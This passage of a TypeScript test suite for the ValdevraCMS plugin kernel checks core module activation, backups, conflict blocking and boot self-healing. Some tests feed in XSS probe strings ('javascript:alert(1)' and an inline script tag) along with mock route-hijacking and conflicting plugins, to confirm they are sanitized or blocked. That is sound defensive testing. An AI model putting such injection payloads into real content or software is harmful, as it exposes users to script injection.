      `Plugin ${pid} blocked by Smart Conflict Guard: ${analysis.blockingIssues.map((b) => b.title).join('; ')}`
    );
    const ok = await kernel.activatePlugin(pid);
    assert.equal(ok, true, `Failed to activate ${pid}`);
  }
  assert.equal(kernel.getSnapshot().enabledPlugins.length, 53);
  // Global activations MUST NOT leak into valdevra-store-pro's linked plugin rail
  assert.equal(kernel.getActiveThemeLinkedPlugins('valdevra-store-pro').length, 4);
});

test('58. Core Catalog & 16 Core SDK Pro plugins pass SDK contracts, folder/source audit, curated sections, pure helpers, and Core SDK kernel isolation', async () => {
  const { CORE_PLUGIN_CATALOG_DATABASE, CORE_PLUGIN_BUNDLES } = await import('../../catalog/corePluginsCatalog');
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');
  const { THEME_CATALOG_DATABASE } = await import('../../catalog/themesCatalog');
  const { buildPluginSettingsSections } = await import('../../components/admin/extensionSettingsSections');

  const { resolveLocaleChain, isRtlLocale, buildLocalizedSlug } = await import('../../core-plugins/valdevra-core-i18n-pro');
  const { tokenizeSearchQuery, scoreSearchEntry } = await import('../../core-plugins/valdevra-core-search-pro');
  const { computeFieldDiffSummary, formatSnapshotTag } = await import('../../core-plugins/valdevra-core-revisions-pro');
  const { slugifyTitle, validateRelationTargets } = await import('../../core-plugins/valdevra-core-schema-architect');
  const { computeFocalObjectPosition, auditMediaAltCompliance } = await import('../../core-plugins/valdevra-core-media-pro');
  const { clampJobConcurrency, classifyScheduledDueState } = await import('../../core-plugins/valdevra-core-scheduler-pro');
  const { buildNamespacedCacheKey, computeCacheHitRate } = await import('../../core-plugins/valdevra-core-cache-pro');
  const { estimateJsonKilobytes, buildSnapshotDescriptor } = await import('../../core-plugins/valdevra-core-backup-snapshots');
  const { hasExcessivePrivilege, auditRolePermissionRisk } = await import('../../core-plugins/valdevra-core-rbac-audit-pro');
  const { isAllowedEmbedHost, sanitizeOutboundUrlStrict } = await import('../../core-plugins/valdevra-core-content-shield');
  const { evaluateSlidingWindowQuota } = await import('../../core-plugins/valdevra-core-rate-shield');
  const { buildWebhookEventEnvelope, shouldDispatchEvent } = await import('../../core-plugins/valdevra-core-webhooks-pro');
  const { classifyHookDuration, summarizeTraceDurations } = await import('../../core-plugins/valdevra-core-telemetry-profiler');
  const { countBlockWords, canPromoteDraftToPublished } = await import('../../core-plugins/valdevra-core-workflow-stages');
  const { computeHexContrastRatio, normalizeCssVarPrefix } = await import('../../core-plugins/valdevra-core-theme-token-bridge');
  const { normalizePackageSlug, buildPortableManifestStub } = await import('../../core-plugins/valdevra-core-cli-sync');

  assert.equal(CORE_PLUGIN_CATALOG_DATABASE.length, 16);
  assert.equal(CORE_PLUGIN_BUNDLES.length, 4);
  assert.equal(PLUGIN_CATALOG_DATABASE.length, 56);

  const bundleIds = CORE_PLUGIN_BUNDLES.flatMap((b) => [...b.pluginIds]);
  assert.equal(new Set(bundleIds).size, 16);

  const readSourceFiles = (baseDir: string) =>
    walkDir(baseDir).map((full) => ({
      relativePath: path.relative(baseDir, full),
      content: fs.readFileSync(full, 'utf8'),
    }));

  // 1. Verify folder validation, SDK contract, source audit, curated sections, and zero dead keys across all 16 Core SDK Pro plugins
  for (const entry of CORE_PLUGIN_CATALOG_DATABASE) {
    assert.equal(entry.isCoreSdkPlugin, true, `${entry.id} must set isCoreSdkPlugin: true`);
    assert.equal(entry.isCore, false, `${entry.id} should be activatable/deactivatable inside Core Pro`);
    assert.ok(entry.coreSubsystem && entry.coreSubsystem.length > 0, `${entry.id} missing coreSubsystem`);
    const pluginWithCfg = entry.plugin as typeof entry.plugin & {
      settingsConfig?: { defaults: Record<string, unknown> };
    };
    assert.ok(pluginWithCfg.settingsConfig, `${entry.id} missing plugin.settingsConfig`);

    const dirPath = path.resolve('src/core-plugins', entry.id);
    const files = readSourceFiles(dirPath);
    const folderReport = validateExtensionFolderFiles('plugin', files, { expectedFolderName: entry.id });
    assert.equal(folderReport.valid, true, `${entry.id} folder invalid: ${folderReport.errors.join(' | ')}`);

    const contract = validateExternalPlugin(entry.plugin);
    assert.equal(contract.valid, true, `${entry.id} contract invalid: ${contract.errors.join(' | ')}`);

    const audit = auditPluginSourceCode(files, entry.plugin.manifest.permissions);
    assert.equal(audit.valid, true, `${entry.id} audit failed: ${JSON.stringify(audit.findings)}`);
    assert.deepEqual(audit.missingPermissions, [], `${entry.id} missing permissions: ${audit.missingPermissions.join(', ')}`);

    const defaults = pluginWithCfg.settingsConfig.defaults;
    const keys = Object.keys(defaults);
    assert.equal(keys.length, 7, `${entry.id} expected 7 curated settings keys`);

    const sections = buildPluginSettingsSections(entry.id, keys, { includeManifestPanel: false });
    assert.equal(sections.length, 2, `${entry.id} expected 2 curated sections`);
    const mappedKeys = sections.flatMap((s) => s.fieldKeys);
    assert.equal(new Set(mappedKeys).size, keys.length, `${entry.id} has duplicate/dropped section keys`);
    assert.deepEqual([...mappedKeys].sort(), [...keys].sort());

    const nonSettingsCode = files
      .filter((f) => f.relativePath !== 'settings.ts')
      .map((f) => f.content)
      .join('\n');
    for (const k of keys) {
      assert.ok(nonSettingsCode.includes(k), `${entry.id} has dead settings key: ${k}`);
    }
  }

  // 2. Pure helper unit checks across all 16 Core SDK Pro modules
  assert.deepEqual(resolveLocaleChain('de', 'fr', 'en'), ['de', 'fr', 'en']);
  assert.equal(isRtlLocale('ar', 'ar,he,fa'), true);
  assert.equal(isRtlLocale('ro', 'ar,he,fa'), false);
  assert.equal(buildLocalizedSlug('/docs/hello', 'fr', true), '/fr/docs/hello');

  assert.deepEqual(tokenizeSearchQuery('a Core SDK Search Engine!'), ['core', 'sdk', 'search', 'engine']);
  assert.ok(scoreSearchEntry({ title: 'Core SDK Search', fields: { excerpt: '' }, blocks: [{ id: 's1', type: 'paragraph', data: { text: 'engine' } }] }, ['search'], { titleWeight: 5, excerptWeight: 2, bodyWeight: 1, fuzzy: true }) >= 5);

  const diffs = computeFieldDiffSummary({ title: 'A', status: 'draft' }, { title: 'B', status: 'draft' });
  assert.deepEqual(diffs, ['title']);
  assert.equal(formatSnapshotTag('snap', 12), 'snap-v12');

  assert.equal(slugifyTitle('Core SDK Architect v2!'), '/core-sdk-architect-v2');
  assert.deepEqual(validateRelationTargets(['a', 'missing'], new Set(['a', 'b']), 5, false).rejectedOrphans, ['missing']);

  assert.equal(computeFocalObjectPosition(25, 75), '25% 75%');
  assert.equal(auditMediaAltCompliance([{ id: 'm1', alt: 'Hero', sizeBytes: 512 }, { id: 'm2', alt: '', sizeBytes: 512 }], 100).missingAltCount, 1);

  assert.equal(clampJobConcurrency(99), 10);
  assert.equal(classifyScheduledDueState('2026-01-01T00:00:00Z', Date.parse('2026-02-01T00:00:00Z')), 'due');

  assert.equal(buildNamespacedCacheKey('cms', 'search', 'q=core'), 'cms:search:q=core');
  assert.equal(computeCacheHitRate(9, 1), 90);

  assert.ok(estimateJsonKilobytes({ ok: true }) >= 1);
  assert.equal(buildSnapshotDescriptor('core', 2, 4, 12).label, 'core (2 entries / 4 plugins)');

  assert.equal(hasExcessivePrivilege(['*']), true);
  assert.deepEqual(
    auditRolePermissionRisk([{ id: 'admin-x', name: 'Admin X', description: 'All access', permissions: ['*'] }],).wildcardRoleIds,
    ['admin-x']
  );

  assert.equal(isAllowedEmbedHost('https://www.youtube.com/embed/1', 'youtube.com,vimeo.com'), true);
  assert.equal(sanitizeOutboundUrlStrict('javascript:alert(1)', true), '#');

  assert.equal(evaluateSlidingWindowQuota([900, 950], 1000, 60000, 2).allowed, false);
  assert.equal(shouldDispatchEvent('content:publish', { dispatchOnContentPublish: true, dispatchOnThemeSwitch: false, dispatchOnPluginToggle: false }), true);
  assert.equal(buildWebhookEventEnvelope('content:publish', 1000, true, true).signed, true);

  assert.equal(classifyHookDuration(12, 50), 'fast');
  assert.equal(summarizeTraceDurations([10, 20, 30]).maxMs, 30);

  assert.equal(countBlockWords([{ data: { text: 'One two three' } }]), 4);
  assert.equal(canPromoteDraftToPublished(5, 10, '', false).ok, false);

  assert.ok(computeHexContrastRatio('#0f172a', '#ffffff') >= 10);
  assert.equal(normalizeCssVarPrefix('Custom-Prefix!'), 'custom-prefix');

  assert.equal(normalizePackageSlug('Valdevra Core CLI!'), 'valdevra-core-cli');
  assert.equal(buildPortableManifestStub('valdevra-core-cli', 'CLI Sync', 'Valdevra').id, 'valdevra-core-cli');

  // 3. Full Kernel lifecycle, isolation from regular pluginCatalog/themes, bundle install, services/commands, deactivation, & backup hydration
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel.registerCatalogPlugin(p);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) kernel.registerCoreCatalogPlugin(c);
  await kernel.boot();

  assert.equal(kernel.getPluginCatalog().length, 56);
  assert.equal(kernel.getCorePluginCatalog().length, 16);
  assert.deepEqual(kernel.getSnapshot().enabledCorePlugins, []);
  assert.equal(kernel.getSnapshot().enabledPlugins.length, 7);

  const batch = await kernel.activateCorePluginsBatch(CORE_PLUGIN_CATALOG_DATABASE.map((c) => c.id));
  assert.equal(batch.activated.length, 16);
  assert.deepEqual(batch.failed, []);
  assert.equal(kernel.getSnapshot().enabledCorePlugins.length, 16);
  // Core SDK plugin activations remain cleanly isolated from theme-linked & regular plugin lists
  assert.equal(kernel.getSnapshot().enabledPlugins.length, 7);

  const i18nSvc = kernel.getRegisteredService<{ getFallbackChain?: (req: string) => string[] }>('core:i18n-matrix');
  assert.ok(i18nSvc?.getFallbackChain);
  assert.deepEqual(i18nSvc!.getFallbackChain('ro'), ['ro', 'en', 'fr']);

  const searchSvc = kernel.getRegisteredService<{ search?: (q: string) => Promise<unknown[]> }>('core:search-index');
  assert.ok(searchSvc?.search);
  assert.ok(Array.isArray(await searchSvc!.search('valdevra')));

  await kernel.updatePluginSettings('valdevra-core-search-pro', { titleWeight: 9 });
  assert.equal(kernel.getPluginSettingsValues('valdevra-core-search-pro').titleWeight, 9);

  // Deactivate one Core SDK plugin and confirm clean disposal
  assert.equal(await kernel.deactivateCorePlugin('valdevra-core-cache-pro'), true);
  assert.equal(kernel.isCorePluginActive('valdevra-core-cache-pro'), false);
  assert.equal(kernel.getSnapshot().enabledCorePlugins.length, 15);
  assert.equal(kernel.disposal.getCount('valdevra-core-cache-pro'), 0);

  // Export & import backup preserves enabledCorePlugins cleanly on fresh kernel
  const backup = kernel.exportBackup();
  assert.equal(backup.enabledCorePlugins?.length, 15);

  const kernel2 = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel2.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel2.registerCatalogPlugin(p);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) kernel2.registerCoreCatalogPlugin(c);
  await kernel2.boot();
  await kernel2.importBackup(backup);

  assert.equal(kernel2.getSnapshot().enabledCorePlugins.length, 15);
  assert.equal(kernel2.isCorePluginActive('valdevra-core-search-pro'), true);
  assert.equal(kernel2.isCorePluginActive('valdevra-core-cache-pro'), false);
  assert.equal(kernel2.getPluginSettingsValues('valdevra-core-search-pro').titleWeight, 9);
});

test('59. ValdevraCMS Core Pro module docking, global-only isolation, batch suite activation, unlinking, and backup hydration', async () => {
  const { CORE_PLUGIN_CATALOG_DATABASE, CORE_PLUGIN_BUNDLES } = await import('../../catalog/corePluginsCatalog');
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');
  const { THEME_CATALOG_DATABASE } = await import('../../catalog/themesCatalog');

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel.registerCatalogPlugin(p);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) kernel.registerCoreCatalogPlugin(c);
  await kernel.boot();

  // 1. Activating a module globally via Catalog -> Core Module leaves coreLinkedModules empty
  assert.equal(await kernel.activateCorePlugin('valdevra-core-i18n-pro'), true);
  assert.equal(kernel.isCorePluginActive('valdevra-core-i18n-pro'), true);
  assert.deepEqual(kernel.getSnapshot().coreLinkedModules, []);
  assert.ok(kernel.getRegisteredService('core:i18n-matrix'));

  // 2. Linking an active global module OR installing a fresh module from inside Core Pro docks it
  assert.equal(await kernel.activateModuleFromCorePro('valdevra-core-i18n-pro'), true);
  assert.equal(await kernel.activateModuleFromCorePro('valdevra-core-search-pro'), true);
  assert.deepEqual([...kernel.getSnapshot().coreLinkedModules].sort(), [
    'valdevra-core-i18n-pro',
    'valdevra-core-search-pro',
  ]);
  assert.ok(kernel.getRegisteredService('core:search-index'));

  // 3. Unlinking from Core Pro removes the menu tab while keeping Core SDK module & service running globally
  await kernel.unlinkModuleFromCorePro('valdevra-core-i18n-pro', { deactivate: false });
  assert.equal(kernel.isCorePluginActive('valdevra-core-i18n-pro'), true);
  assert.equal(kernel.isModuleLinkedToCorePro('valdevra-core-i18n-pro'), false);
  assert.ok(kernel.getRegisteredService('core:i18n-matrix'));

  // 4. Deactivating removes from both enabledCorePlugins and coreLinkedModules and disposes cleanly
  assert.equal(await kernel.deactivateCorePlugin('valdevra-core-search-pro'), true);
  assert.equal(kernel.isCorePluginActive('valdevra-core-search-pro'), false);
  assert.equal(kernel.isModuleLinkedToCorePro('valdevra-core-search-pro'), false);
  assert.equal(kernel.disposal.getCount('valdevra-core-search-pro'), 0);

  // 5. Batch suite activation from inside Core Pro docks all modules in the suite
  const firstBundle = CORE_PLUGIN_BUNDLES[0]!;
  const batchRes = await kernel.activateCoreModulesBatchFromCorePro(firstBundle.pluginIds);
  assert.equal(
    batchRes.activated.length + batchRes.linkedExisting.length,
    firstBundle.pluginIds.length
  );
  for (const mid of firstBundle.pluginIds) {
    assert.equal(kernel.isCorePluginActive(mid), true);
    assert.equal(kernel.isModuleLinkedToCorePro(mid), true);
  }

  // 6. Backup export/import preserves coreLinkedModules cleanly
  const backup = kernel.exportBackup();
  assert.deepEqual([...(backup.coreLinkedModules ?? [])].sort(), [...firstBundle.pluginIds].sort());

  const kernel2 = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel2.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel2.registerCatalogPlugin(p);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) kernel2.registerCoreCatalogPlugin(c);
  await kernel2.boot();
  await kernel2.importBackup(backup);

  assert.deepEqual([...kernel2.getSnapshot().coreLinkedModules].sort(), [...firstBundle.pluginIds].sort());
});

test('60. Strict Core SDK Pro exclusivity and live kernel runtime extension across all 16 Core Module Pro packages', async () => {
  const { CORE_PLUGIN_CATALOG_DATABASE } = await import('../../catalog/corePluginsCatalog');
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');
  const { THEME_CATALOG_DATABASE } = await import('../../catalog/themesCatalog');
  const { checkPluginCompliance } = await import('../compliance');

  // 1. None of the 16 Core Modules appear in standard PLUGIN_CATALOG_DATABASE and all pass core-sdk-pro-only compliance
  const userPluginIds = new Set(PLUGIN_CATALOG_DATABASE.map((p) => p.id));
  for (const entry of CORE_PLUGIN_CATALOG_DATABASE) {
    assert.equal(userPluginIds.has(entry.id), false, `${entry.id} leaked into PLUGIN_CATALOG_DATABASE`);
    const comp = checkPluginCompliance(entry.plugin, new Set(['valdevra-core-pro']));
    assert.equal(comp.valid, true, `${entry.id} compliance failed`);
    const exclItem = comp.items.find((i) => i.id === 'core-sdk-pro-only');
    assert.equal(exclItem?.status, 'pass', `${entry.id} missing core-sdk-pro-only check`);
  }

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel.registerCatalogPlugin(p);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) kernel.registerCoreCatalogPlugin(c);
  await kernel.boot();

  // 2. Enforce kernel boundary: Core Modules cannot be registered, added to account, linked to themes, or activated as user plugins
  const sampleCore = CORE_PLUGIN_CATALOG_DATABASE[0]!;
  assert.throws(
    () => kernel.registerCatalogPlugin(sampleCore),
    /exclusively in the Core Catalog/
  );
  await assert.rejects(
    () => kernel.registerExternalPlugin(sampleCore.plugin),
    /exclusive to ValdevraCMS Core Pro/
  );
  assert.equal(await kernel.addPluginToAccount(sampleCore.id), false);
  assert.equal(await kernel.activatePlugin(sampleCore.id), false);
  assert.equal(await kernel.activatePluginFromTheme('valdevra-store-pro', sampleCore.id), false);
  const badBatch = await kernel.activatePluginsBatch([sampleCore.id]);
  assert.equal(badBatch.activated.length, 0);
  assert.equal(badBatch.failed.length, 1);
  assert.equal(kernel.isCorePluginActive(sampleCore.id), false);

  // 3. Activate & dock all 16 Core Modules inside Core Pro and verify every module registers live services AND active hooks/commands
  const coreBatch = await kernel.activateCoreModulesBatchFromCorePro(
    CORE_PLUGIN_CATALOG_DATABASE.map((c) => c.id)
  );
  assert.equal(coreBatch.activated.length, 16);
  assert.deepEqual(coreBatch.failed, []);

  for (const entry of CORE_PLUGIN_CATALOG_DATABASE) {
    assert.equal(kernel.disposal.getCount(entry.id) >= 3, true, `${entry.id} expected >= 3 tracked Core Pro registrations`);
  }

  // 4. Verify live runtime extensions fired by kernel operations
  // 4a. Content Shield sanitizes unsafe HTML & upgrades outbound URL + Revisions Pro tags snapshot with field diff
  const saved = await kernel.saveEntry(
    {
      typeId: 'post',
      title: 'Core Runtime Extension Article',
      slug: '/Core Runtime Extension Article',
      status: 'published',
      fields: {
        excerpt: 'Testing live Core Pro module hooks.',
        affiliateUrl: 'http://shop.example.com/item',
      },
      blocks: [
        {
          id: 'blk-1',
          type: 'paragraph',
          data: { text: '<p>Clean copy</p><script>alert(1)</script>' },
        },
      ],
    },
    'Initial publish'
  );
  assert.equal(String(saved.blocks[0]?.data?.text ?? '').includes('<script'), false);
  assert.equal(saved.fields.affiliateUrl, 'https://shop.example.com/item');
  assert.equal(saved.slug, '/core-runtime-extension-article');
  assert.ok(saved.revisions[0]?.note?.startsWith('[rev-v1]'), `Expected [rev-v1] tag, got ${saved.revisions[0]?.note}`);

  // 4b. Media Pro populates missing alt text via media:beforeAdd hook
  const addedMedia = await kernel.addMediaItem({
    filename: 'studio-showcase-banner.png',
    url: '/uploads/studio-showcase-banner.png',
    mimeType: 'image/png',
    alt: '',
    sizeBytes: 42_000,
    uploadedBy: 'admin',
  });
  assert.equal(addedMedia.alt, 'studio showcase banner');

  // 4c. Theme Token Bridge injects custom prefix CSS variables into getFrontendTokenStyles()
  const frontendStyles = kernel.getFrontendTokenStyles() as Record<string, string>;
  assert.equal(frontendStyles['--valdevra-bridge-accent-fallback'], '#2563EB');
  assert.equal(frontendStyles['--valdevra-bridge-container-max'], '1280px');

  // 4d. Telemetry Profiler captured live save trace samples
  const profilerSvc = kernel.getRegisteredService<{ getSummary?: () => { count: number; avgMs: number } }>('core:profiler');
  assert.ok((profilerSvc?.getSummary?.().count ?? 0) >= 1, 'Expected profiler to record live save trace');

  // 4e. Webhooks Pro captured content:afterSave & respects theme switch when enabled
  await kernel.updatePluginSettings('valdevra-core-webhooks-pro', { dispatchOnThemeSwitch: true });
  await kernel.switchTheme('valdevra-minimal');
  const webhooksSvc = kernel.getRegisteredService<{ listQueuedEnvelopes?: () => Promise<Array<{ event: string }>> }>('core:webhooks-pro');
  const queued = (await webhooksSvc?.listQueuedEnvelopes?.()) ?? [];
  assert.ok(queued.some((q) => q.event === 'content:afterSave'));
  assert.ok(queued.some((q) => q.event === 'theme:switched'));
});

test('61. Slimmed ValdevraCMS Core Pro exposes strict SDK Core only while remaining backward-compatible with legacy configs', async () => {
  const {
    CORE_PRO_DEFAULTS,
    CORE_PRO_SECTIONS,
    coreProUnifiedSchema,
    resolveCoreProSettings,
  } = await import('../../modules/core-pro');

  // Performance & Cache and bloated UI/retention toggles are moved out of strict Core Pro
  assert.equal(
    CORE_PRO_SECTIONS.some((s) => (s.id as string) === 'performance'),
    false
  );
  assert.equal(CORE_PRO_SECTIONS.length, 9);
  assert.equal(
    CORE_PRO_SECTIONS.some((s) => s.id === 'observability'),
    true
  );
  assert.equal('enableScopedPluginCache' in CORE_PRO_DEFAULTS, false);
  assert.equal('auditLogRetentionDays' in CORE_PRO_DEFAULTS, false);
  assert.equal('strictUniqueSlugs' in CORE_PRO_DEFAULTS, false);
  assert.equal('blockInlineScriptsAndUnsafeUrls' in CORE_PRO_DEFAULTS, false);

  // Strict schema + legacy config import tolerance: extra keys from older backups are stripped safely
  const legacyExport = {
    autoTrimSlugs: false,
    defaultExcerptLength: 200,
    enforceRevisionNotes: true,
    enableScopedPluginCache: true,
    auditLogRetentionDays: 90,
    strictUniqueSlugs: true,
  };
  const resolved = resolveCoreProSettings({
    'valdevra-core-pro': legacyExport,
  });
  assert.equal(resolved.autoTrimSlugs, false);
  assert.equal(resolved.defaultExcerptLength, 200);
  assert.equal(resolved.enforceRevisionNotes, true);
  assert.equal(
    'enableScopedPluginCache' in (resolved as Record<string, unknown>),
    false
  );
  assert.equal(coreProUnifiedSchema.safeParse(resolved).success, true);
});

test('62. Core SDK Pro <-> Core Module Pro & Core Module Pro <-> Core Module Pro conflict verifier blocks clashes, resolves swaps, and self-heals boot', async () => {
  const { CORE_PLUGIN_CATALOG_DATABASE } = await import('../../catalog/corePluginsCatalog');
  const { coreProPlugin } = await import('../../modules/core-pro');

  const createBootedKernel = async (seedOverride?: ReturnType<typeof createSeedState>) => {
    const k = new ValdevraKernel({
      adapter: new MemoryDataAdapter(seedOverride ?? createSeedState()),
      disableBroadcast: true,
    });
    k.registerPlugin(coreProPlugin);
    for (const c of CORE_PLUGIN_CATALOG_DATABASE) {
      k.registerCoreCatalogPlugin(c);
    }
    await k.boot();
    return k;
  };

  // 1. All 16 built-in Core Catalog modules pass live conflict audit cleanly
  const kernel = await createBootedKernel();
  await kernel.activateCoreModulesBatchFromCorePro(
    CORE_PLUGIN_CATALOG_DATABASE.map((c) => c.id)
  );
  const healthyAudit = kernel.verifyCoreStackConflicts();
  assert.equal(healthyAudit.valid, true, JSON.stringify(healthyAudit));
  assert.equal(healthyAudit.blockingConflicts.length, 0);
  assert.equal(healthyAudit.activeCoreModuleCount, 16);

  // 2. Core SDK Pro <-> Core Module Pro explicit conflict cannot be activated or bypassed with replace-conflicts
  const antiCoreModule = defineValdevraPlugin({
    manifest: {
      id: 'core-anti-sdk-driver',
      name: 'Legacy Core Override Driver',
      version: '1.0.0',
      author: 'QA',
      description: 'Declares explicit conflict with valdevra-core-pro.',
      isCoreSdkPlugin: true,
      conflicts: {
        'valdevra-core-pro': 'Replaces Core Pro lifecycle loop directly',
      },
      permissions: ['services:register'],
    },
    onActivate(api) {
      api.services.register('core:anti-override', () => true);
    },
  });
  kernel.registerCoreCatalogPlugin({
    id: antiCoreModule.manifest.id,
    plugin: antiCoreModule,
    category: 'Diagnostics',
    tags: ['test'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Test Override',
  });

  const blockedCoreActivation = await kernel.activateModuleFromCorePro(antiCoreModule.manifest.id);
  assert.equal(blockedCoreActivation, false);
  assert.equal(kernel.isCorePluginActive(antiCoreModule.manifest.id), false);
  assert.equal(kernel.getLastActivationAnalysis()?.canReplaceConflicts, false);
  assert.equal(
    kernel
      .getLastActivationAnalysis()
      ?.issues.some((i) => i.kind === 'core-sdk-conflict' && !i.canReplaceConflict),
    true
  );

  // Attempting 'replace-conflicts' must STILL fail to protect Core SDK Pro
  const bypassAttempt = await kernel.activateModuleFromCorePro(antiCoreModule.manifest.id, {
    resolution: 'replace-conflicts',
  });
  assert.equal(bypassAttempt, false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('valdevra-core-pro'), true);

  // 3. Protected Core Admin Route collision blocks module
  const routeHijackModule = defineValdevraPlugin({
    manifest: {
      id: 'core-route-hijack',
      name: 'Core Route Hijack',
      version: '1.0.0',
      author: 'QA',
      description: 'Attempts to register /admin/core route.',
      isCoreSdkPlugin: true,
      permissions: ['routes:admin'],
    },
    onActivate(api) {
      api.routes.registerAdminRoute({
        id: 'hijack-core-route',
        path: '/admin/core',
        title: 'Hijacked Core',
        Component: () => null,
      });
    },
  });
  kernel.registerCoreCatalogPlugin({
    id: routeHijackModule.manifest.id,
    plugin: routeHijackModule,
    category: 'Diagnostics',
    tags: ['test'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Route Hijack',
  });
  assert.equal(await kernel.activateModuleFromCorePro(routeHijackModule.manifest.id), false);
  assert.equal(kernel.isCorePluginActive(routeHijackModule.manifest.id), false);

  // 4. Strict-block policy overlap audit (autoTrimSlugs + valdevra-core-schema-architect)
  await kernel.updatePluginSettings('valdevra-core-pro', {
    ...kernel.getPluginSettingsValues('valdevra-core-pro'),
    conflictResolutionMode: 'strict-block',
    autoTrimSlugs: true,
  });
  const strictAudit = kernel.verifyCoreStackConflicts();
  assert.equal(strictAudit.valid, false);
  assert.equal(
    strictAudit.blockingConflicts.some(
      (c) =>
        c.scope === 'core-sdk-to-module' &&
        c.sourceId === 'valdevra-core-schema-architect' &&
        c.targetId === 'valdevra-core-pro'
    ),
    true
  );
  await kernel.updatePluginSettings('valdevra-core-pro', {
    ...kernel.getPluginSettingsValues('valdevra-core-pro'),
    conflictResolutionMode: 'smart',
  });

  // 5. Core Module Pro <-> Core Module Pro exclusiveDomain conflict + 'replace-conflicts' resolution
  const altCacheDriver = defineValdevraPlugin({
    manifest: {
      id: 'valdevra-core-alt-cache',
      name: 'Core Alt Cache Driver',
      version: '1.0.0',
      author: 'QA',
      description: 'Alternative cache engine claiming core-cache-driver.',
      isCoreSdkPlugin: true,
      exclusiveDomain: 'core-cache-driver',
      permissions: ['services:register'],
    },
    onActivate(api) {
      api.services.register('core:alt-cache-driver', () => ({ ok: true }));
    },
  });
  kernel.registerCoreCatalogPlugin({
    id: altCacheDriver.manifest.id,
    plugin: altCacheDriver,
    category: 'Performance',
    tags: ['cache'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Alt Cache Engine',
  });

  // Blocked first because valdevra-core-cache-pro is already active in core-cache-driver
  assert.equal(await kernel.activateModuleFromCorePro(altCacheDriver.manifest.id), false);
  assert.equal(kernel.isCorePluginActive('valdevra-core-cache-pro'), true);
  assert.equal(kernel.isCorePluginActive(altCacheDriver.manifest.id), false);
  assert.equal(kernel.getLastActivationAnalysis()?.canReplaceConflicts, true);

  // Batch attempt records it in blocked[]
  const batchCheck = await kernel.activateCoreModulesBatchFromCorePro([altCacheDriver.manifest.id]);
  assert.equal(batchCheck.blocked.length, 1);
  assert.equal(batchCheck.activated.length, 0);

  // Resolving via replace-conflicts swaps out valdevra-core-cache-pro and keeps Core Pro active
  assert.equal(
    await kernel.activateModuleFromCorePro(altCacheDriver.manifest.id, {
      resolution: 'replace-conflicts',
    }),
    true
  );
  assert.equal(kernel.isCorePluginActive(altCacheDriver.manifest.id), true);
  assert.equal(kernel.isCorePluginActive('valdevra-core-cache-pro'), false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('valdevra-core-pro'), true);

  // 5b. Core Module declaring blocked or disabled NPM dependency is blocked
  const blockedNpmModule = defineValdevraPlugin({
    manifest: {
      id: 'valdevra-core-bad-npm',
      name: 'Core Blocked NPM Extension',
      version: '1.0.0',
      author: 'QA',
      description: 'Declares disallowed axios package.',
      isCoreSdkPlugin: true,
      npmDependencies: { axios: '^1.0.0' },
      permissions: [],
    },
  });
  kernel.registerCoreCatalogPlugin({
    id: blockedNpmModule.manifest.id,
    plugin: blockedNpmModule,
    category: 'Diagnostics',
    tags: ['npm'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Blocked NPM',
  });
  assert.equal(await kernel.activateModuleFromCorePro(blockedNpmModule.manifest.id), false);
  assert.equal(
    kernel
      .getLastActivationAnalysis()
      ?.blockingIssues.some((i) => i.kind === 'npm-library-blocked'),
    true
  );

  // 6. boot() self-heals conflicting persisted enabledCorePlugins safely
  const conflictedSeed = createSeedState();
  conflictedSeed.enabledCorePlugins = [
    'valdevra-core-cache-pro',
    altCacheDriver.manifest.id,
    antiCoreModule.manifest.id,
  ];
  const healKernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(conflictedSeed),
    disableBroadcast: true,
  });
  healKernel.registerPlugin(coreProPlugin);
  for (const c of CORE_PLUGIN_CATALOG_DATABASE) {
    healKernel.registerCoreCatalogPlugin(c);
  }
  healKernel.registerCoreCatalogPlugin({
    id: altCacheDriver.manifest.id,
    plugin: altCacheDriver,
    category: 'Performance',
    tags: ['cache'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Alt Cache Engine',
  });
  healKernel.registerCoreCatalogPlugin({
    id: antiCoreModule.manifest.id,
    plugin: antiCoreModule,
    category: 'Diagnostics',
    tags: ['test'],
    isCoreSdkPlugin: true,
    coreSubsystem: 'Test Override',
  });

  await healKernel.boot();
  assert.equal(healKernel.isCorePluginActive('valdevra-core-cache-pro'), true);
  assert.equal(healKernel.isCorePluginActive(altCacheDriver.manifest.id), false);
  assert.equal(healKernel.isCorePluginActive(antiCoreModule.manifest.id), false);
  assert.equal(
    healKernel.getSnapshot().diagnostics.some((d) => d.source === 'self-heal'),
    true
  );
});

